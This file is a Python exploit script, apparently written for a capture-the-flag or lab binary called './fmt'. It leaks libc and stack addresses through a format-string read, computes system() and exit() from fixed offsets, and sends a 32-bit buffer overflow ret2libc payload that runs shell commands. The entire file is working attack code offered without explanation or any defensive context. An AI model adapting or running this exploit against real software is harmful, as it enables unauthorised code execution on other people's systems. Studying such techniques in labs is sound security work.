#!/usr/bin/env python3
import os, pty, subprocess, struct, time, select, sys, re

FMT = b"%2$p|%6$p\n"
SYSTEM_OFF = 0x53d20
EXIT_OFF   = 0x402f0
STDIN_OFF  = 0x2355a0
p32=lambda x: struct.pack("<I",x)

def read_for(fd, timeout=3.0):
    buf=b""; end=time.time()+timeout
    while time.time()<end:
        r,_,_=select.select([fd],[],[],0.2)
        if r:
            try: d=os.read(fd,4096)
            except OSError: break
            if not d: break
            buf+=d
    return buf

master, slave = pty.openpty()
p = subprocess.Popen(["./fmt"], stdin=slave, stdout=slave, stderr=slave, preexec_fn=os.setsid)
os.close(slave)
buf=read_for(master,1.0)
os.write(master, FMT)
buf=read_for(master,1.0)
print("raw:",buf)
m=re.search(rb"0x[0-9a-f]+\|0x[0-9a-f]+", buf)
a,b=m.group(0).split(b"|")
libc=int(a,16)-STDIN_OFF
stack=int(b,16)
bufaddr=stack-0x5c
system=libc+SYSTEM_OFF
exit_=libc+EXIT_OFF
payload=b"A"*112+p32(system)+p32(exit_)+p32(bufaddr+128)+b"id; echo MARK$((2+2))\x00"
print("bufaddr=%x system=%x"%(bufaddr,system))
os.write(master,payload+b"\n")
time.sleep(0.5)
print("alive:",p.poll())
out=read_for(master,2.0)
print(out.decode(errors="replace"))
print("alive2:",p.poll())
try: p.kill()
except: pass
